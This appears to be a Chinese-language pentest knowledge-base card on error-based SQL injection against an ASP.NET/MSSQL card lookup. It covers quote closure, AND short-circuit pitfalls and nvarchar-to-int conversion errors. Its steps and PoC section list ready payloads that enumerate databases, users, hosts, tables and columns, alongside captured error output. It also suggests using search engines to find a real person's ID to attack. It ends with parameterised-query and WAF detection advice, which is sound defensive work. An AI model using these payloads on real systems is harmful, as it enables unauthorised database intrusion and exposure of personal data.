---
id: web-generic-sqli-mssql-or-condition-and-short-circuit-id-exist-error-extraction
title: MSSQL 报错注入「出库不出表」误区：注入点在 or a.xxxcode='<input>' 字符串里（注释符无效，须 ' and (子查询)>0 and '1'='1 闭合整个表达式）；AND 连接时 ID 不存在则 0 短路不求值——改 OR 或先用搜索引擎社到存在的 ID，再借 >0 的 nvarchar→int 转换报错爆库/表/字段
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-or-condition-and-short-circuit-id-exist-cast-error-extraction
tags:
- sqli
- mssql
- error-based
- manual-testing
- sql-closure
- short-circuit
- type-conversion
- web
- aspnet
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1440
  verified_at: '2026-12-20T20:58:07+08:00'
  notes: 已对照原文核对：注入点 or a.xxxcode='<input>' 闭合（注释符无效须 ' and ... and '1'='1）、AND 短路致 ID 不存在不求值、改用 OR 或搜索引擎社工存在 ID、nvarchar→int 转换报错爆库/表/字段（原文止于字段名 ServiceID）均与原文一致；dedup 仅自身命中 duplicate，其余 related 非同链。
url: /docs/web/generic/sqli/web-generic-sqli-mssql-or-condition-and-short-circuit-id-exist-error-extraction/
draft: false
kb_aliases:
- 出库不出表
- and or 短路 注入
- MSSQL 转换报错注入
- nvarchar 转换成数据类型 int 时失败
- 注释符无效 闭合 '1'='1
- or a.xxxcode 处注入
- ID 不存在 不回显
- 搜索引擎 社工 ID
- ''' and @@version>0 and ''1''=''1'
---

## 一句话结论

一个 ASP.NET + MSSQL 的卡号查询：输入号码后发两个请求（是否存在返回 0/1；存在才返回个人信息）。注入点在 `... or a.xxxcode = '<输入>'` 这种 OR 链条件的字符串里，注释符无效，须用 `' and @@version>0 and '1'='1` 把引号配对闭合整个表达式；用 AND 连接时左侧「ID 存在」为 0 会短路，后面的 `(子查询)>0` 根本不被求值 → 怎么构造都不报错（作者一度以为“出库不出表”）；改用 OR 连接，或先用搜索引擎社到一个存在的 ID 让左值为 1，才能让 `and (子查询)>0` 触发 MSSQL 的 nvarchar→int 转换报错，把库名/表名/字段名带出来（`and (select top 1 name from [库].sys.all_objects where type='U' and is_ms_shipped=0)>0`、`and (select top 1 COLUMN_NAME from [库].information_schema.columns where TABLE_NAME='表名')>0`）。

## 原理

- **两个请求**：输入号码后前端发两个查询——请求 A 判断卡号是否存在（响应就是 0/1，如 Content-Length: 1 的 "0"）；请求 B 查卡号对应的个人信息（存在才返回 JSON，不存在返回 "[]"）。两者互相独立：不管是否存在都会去查个人信息，但注入点在存在性判断那条查询里。
- **从报错反推注入点形态**：payload1 `' select @@version` 报 `关键字 'select' 附近有语法错误`（引号后直接接 select 缺 and）；payload2 `' and @@version` 的响应却是 `' or a.<字段>code=' 附近有语法错误` —— 这个报错来自代码里原有的 SQL 片段（不是 payload 本身），说明输入被拼进形如 `... or a.<x>code = '<输入>'` 的字符串比较里（输入还可能出现在不止一处），注释符（`--`、`#` 等）试过都无用。
- **闭合方式**：只能把引号配对闭合整个表达式——payload4 `' and @@version>0 and '1'='1`。此时 SQL 里的表达式形如 `... or a.xxxcode = '' and @@version>0 and '1'='1'`，右侧 `@@version > 0` 让 MSSQL 把版本字符串当 int 比较，类型转换失败并在报错里回显整个版本串：`在将 nvarchar 值 'Microsoft SQL Server 2008 (RTM) - 10.0.1600.22 (X64) ...' 转换成数据类型 int 时失败` → 确认 MSSQL。
- **为什么用内置函数 + `>0`**：数据库的内置函数（`@@version`、`db_name()`、`user_name()`、`@@servername`）返回值是整个字符串，与 int 0 做 `>` 比较会因隐式类型转换失败而报错，值就被写进错误信息；这比布尔盲注/时间盲注直接得多。利用数据库查询的优先级，内置函数会优先执行。
- **「出库不出表」的真相（原文关键点）**：爆库 `db_name()>0`、当前用户 `user_name()>0`、主机名 `@@servername>0` 能出，但爆表时怎么构造都没回显。原因是 SQL 的 and/or 求值：
  - `and` 连接：执行结果是 `ID查询结果 AND payload查询结果 AND 1`。ID 不存在时 ID 查询结果为 0，`0 and ...` 最终结果为 0，后面的 `(子查询)>0` 比较不求值 → 不报错、无回显；ID 存在（结果 1）且 payload 为 1 时整体为 1，才会触发比较报错。
  - `or` 连接：不论 ID 查询结果是 0 还是 1，都会走到下一步比较 payload 查询结果与 0 的大小，报错 → 能爆表。
  - 所以用不存在的 ID 打 `and`，看起来就像“出库不出表”（payload 其实没错，是被短路了）。
- **解法**：改用 OR 连接；或像原文那样“社会工程学”——用搜索引擎搜到一个真实存在的号码/ID 再打 `and`（原文：社一个存在的用户 ID 号，两个请求分别判断存在并返回用户信息），之后爆表、爆字段都恢复正常。

## 触发条件

- ASP.NET + MSSQL（报错为中文 SQL Server 错误信息，且应用把 SQL 错误回显到响应）。
- 注入点在 `or a.xxxcode = '<输入>'` 这类 OR 链条件的字符串字面量里（输入可能被拼接多处），注释符不可用/被过滤。
- 存在 ID 存在性判断；用 `and` 连接时左操作数的真假决定 payload 是否求值。

## 利用步骤

1. 观察两个请求（存在性 0/1；个人信息 JSON），确认有数据库查询。
2. 定闭合 + 定 DB：`' and @@version>0 and '1'='1` → `将 nvarchar 值 'Microsoft SQL Server 2008 ...' 转换成数据类型 int 时失败`。
3. 用内置函数爆库名/用户/主机名：`' and db_name()>0 and '1'='1`、`' and user_name()>0 and '1'='1`、`' and @@servername>0 and '1'='1`。
4. 爆表没回显时先检查 ID 是否存在 + 连接用 and 还是 or：换 OR 连接，或通过搜索引擎社一个存在的 ID（让左操作数为 1）再打 `and`。
5. 枚举（值通过 nvarchar→int 转换报错带出）：
   - `' and (SELECT top 1 Name FROM Master..SysDatabases)>0 and '1'='1`（爆其他库）
   - `' and (select top 1 name from [库名].sys.all_objects where type='U' AND is_ms_shipped=0)>0 and '1'='1`（爆表）
   - `' and (select top 1 COLUMN_NAME from [库名].information_schema.columns where TABLE_NAME='表名')>0 and '1'='1`（爆字段，原文最终到 ServiceID 列）

## PoC

```
# 确认闭合与 DB 类型（报错带版本）
' and @@version>0 and '1'='1

# 爆库 / 当前用户 / 主机名（原文 payload5-7，补上开头的单引号闭合）
' and db_name()>0 and '1'='1
' and user_name()>0 and '1'='1
' and @@servername>0 and '1'='1

# 爆表 / 爆字段（ID 存在或用 OR 连接时才被求值）
' and (SELECT top 1 Name FROM Master..SysDatabases)>0 and '1'='1
' and (select top 1 name from [库名].sys.all_objects where type='U' AND is_ms_shipped=0)>0 and '1'='1
' and (select top 1 COLUMN_NAME from [库名].information_schema.columns where TABLE_NAME='表名')>0 and '1'='1
```

原文响应报错摘录：

```
关键字 'select' 附近有语法错误。'91...' 附近有语法错误。关键字 'select' 附近有语法错误。
' or a.<打码>code=' 附近有语法错误。 ' or a.<打码>code=' 附近有语法错误。
在将 nvarchar 值 'Microsoft SQL Server 2008 (RTM) - 10.0.1600.22 (X64) Jul 9 2008 14:17:44 Copyright (c) 1988-2008 Microsoft Corporation Enterprise Edition (64-bit) on Windows NT 6.1 (Build 7601: Service Pack 1)' 转换成数据类型 int 时失败。
在将 nvarchar 值 'ServiceID' 转换成数据类型 int 时失败。
```

## 变体与关联

- 同类短路/闭合卡：[[web-generic-sqli-zzcms-adv2-update-bitwise-or-time-blind]]（MySQL UPDATE 目标行不存在时 and 短路 → 位或强制求值）、[[web-generic-sqli-taocms-getlist-delist-update-multi-sink]]（and 短路与 id 是否存在的利用）、[[web-generic-sqli-boolean-blind-parenthesis-closure-discovery]]（先定闭合再盲注）。
- MSSQL 报错取数：[[web-generic-sqli-mssql-error-stuff-quotename-batch-dump]]（convert(int, stuff(...)) 一次拖库）、[[web-generic-sqli-mssql-bitnot-negation-type-error-safedog]]（`~` 按位取反构造负整数并交换操作数绕过安全狗）、[[web-generic-sqli-mssql-function-arg-cast-error-waf-vector]]（转换报错替代向量）。
- 变体：原文指出 `or` 连接时 payload 必被求值（可 `' or (子查询)>0 and '1'='1` 形式，原文未给具体样例）；无回显时也可考虑时间盲注。作者先用 sqlmap（`--delay 10 --time-sec 15 --timeout 20 --tamper`）没跑出结论，不能据此判定无注入（tamper 未构造出合适闭合；短时间频繁请求还会被禁 IP）。

## 检测与防御

- 预防：全部参数化查询（SqlParameter），包括 `or a.xxxcode = @p` 这种条件位置；关闭详细 SQL 报错回显（customErrors Off / 不把数据库错误写到响应）。
- 检测：WAF/日志关注 `@@version`、`db_name()`、`sys.all_objects`、`information_schema.columns`、`>0 and '1'='1` 等模式，以及响应中的 `转换成数据类型 int 时失败`、`附近有语法错误`。
- 边界：原文未给出应用源码/接口名（URL 中 Common.aspx?type=Get... 已打码），SQL 完整模板未在原文出现；仅按报错与求值逻辑推断。
